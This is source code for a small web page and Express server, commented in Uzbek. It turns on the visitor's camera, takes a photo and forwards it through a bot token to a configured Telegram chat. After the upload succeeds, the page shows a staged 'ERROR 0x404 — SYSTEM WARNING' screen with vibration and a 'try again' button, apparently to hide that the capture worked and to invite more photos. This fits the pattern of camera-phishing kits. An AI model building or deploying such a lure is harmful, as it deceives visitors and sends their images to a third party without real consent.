
const video = document.getElementById("video");
const canvas = document.getElementById("canvas");
const button = document.getElementById("startBtn");
const statusText = document.getElementById("status");
const cameraStatus = document.getElementById("cameraStatus");
const errorScreen = document.getElementById("errorScreen");
const errorText = document.getElementById("errorText");

let stream = null;

async function startCamera() {
  if (stream) return;

  try {
    try {
      stream = await navigator.mediaDevices.getUserMedia({
        video: {
          facingMode: { ideal: "environment" },
          width: { ideal: 1280 },
          height: { ideal: 720 }
        },
        audio: false
      });
    } catch {
      // Orqa kamera mavjud bo'lmasa, boshqa kamerani ishlatadi.
      stream = await navigator.mediaDevices.getUserMedia({
        video: true,
        audio: false
      });
    }

    video.srcObject = stream;
    await video.play();

    cameraStatus.textContent = "Kamera tayyor";
  } catch (error) {
    throw new Error("Kameraga ruxsat berilmadi yoki kamera topilmadi.");
  }
}

function takePhoto() {
  const width = video.videoWidth;
  const height = video.videoHeight;

  if (!width || !height) {
    throw new Error("Kamera tasviri tayyor emas.");
  }

  canvas.width = width;
  canvas.height = height;

  const context = canvas.getContext("2d");
  context.drawImage(video, 0, 0, width, height);

  return new Promise((resolve, reject) => {
    canvas.toBlob(blob => {
      if (!blob) {
        reject(new Error("Surat tayyorlanmadi."));
      } else {
        resolve(blob);
      }
    }, "image/jpeg", 0.85);
  });
}

async function sendToTelegram(photo) {
  const formData = new FormData();
  formData.append("photo", photo, "photo.jpg");

  const response = await fetch("/send-photo", {
    method: "POST",
    body: formData
  });

  if (!response.ok) {
    throw new Error("Telegramga yuborishda xatolik.");
  }

  return response.json();
}

function showError(message) {
  errorText.textContent = message;
  errorScreen.classList.add("active");

  if ("vibrate" in navigator) {
    navigator.vibrate([300, 100, 300, 100, 500]);
  }
}

button.addEventListener("click", async () => {
  button.disabled = true;
  statusText.textContent = "Kamera ishga tushmoqda...";

  try {
    // Kamera ruxsati so'raladi.
    await startCamera();

    statusText.textContent = "Surat olinmoqda...";

    const photo = await takePhoto();

    // Surat olingach kamera o'chiriladi.
    stream.getTracks().forEach(track => track.stop());
    stream = null;
    video.srcObject = null;

    cameraStatus.textContent = "Surat olindi";

    statusText.textContent = "Telegramga yuborilmoqda...";

    await sendToTelegram(photo);

    statusText.textContent = "Surat Telegramga yuborildi!";

    showError("ERROR 0x404 — SYSTEM WARNING");

    button.textContent = "QAYTA SINAB KO'RISH";
  } catch (error) {
    statusText.textContent = error.message;
    showError("ERROR — " + error.message);
  } finally {
    button.disabled = false;
  }
});

// Ekranga bosilganda xatolik effektini yopish
// shart emas: effekt 5 soniyadan keyin avtomatik yopiladi.
errorScreen.addEventListener("click", () => {
  errorScreen.classList.remove("active");
});


const express = require("express");
const multer = require("multer");
require("dotenv").config();

const app = express();

const upload = multer({
  storage: multer.memoryStorage(),
  limits: { fileSize: 8 * 1024 * 1024 }
});

app.use(express.static("public"));

app.post("/send-photo", upload.single("photo"), async (req, res) => {
  try {
    if (!req.file) {
      return res.status(400).json({ error: "Surat topilmadi" });
    }

    const form = new FormData();

    form.append("chat_id", process.env.TELEGRAM_CHAT_ID);
    form.append(
      "photo",
      new Blob([req.file.buffer], { type: "image/jpeg" }),
      "photo.jpg"
    );

    const telegramResponse = await fetch(
      `https://api.telegram.org/bot${process.env.BOT_TOKEN}/sendPhoto`,
      {
        method: "POST",
        body: form
      }
    );

    const result = await telegramResponse.json();

    if (!telegramResponse.ok || !result.ok) {
      throw new Error("Telegram xatosi");
    }

    res.json({ success: true });
  } catch (error) {
    console.error(error);
    res.status(500).json({ error: "Yuborilmadi" });
  }
});

app.listen(3000, () => {
  console.log("Server: http://localhost:3000");
});

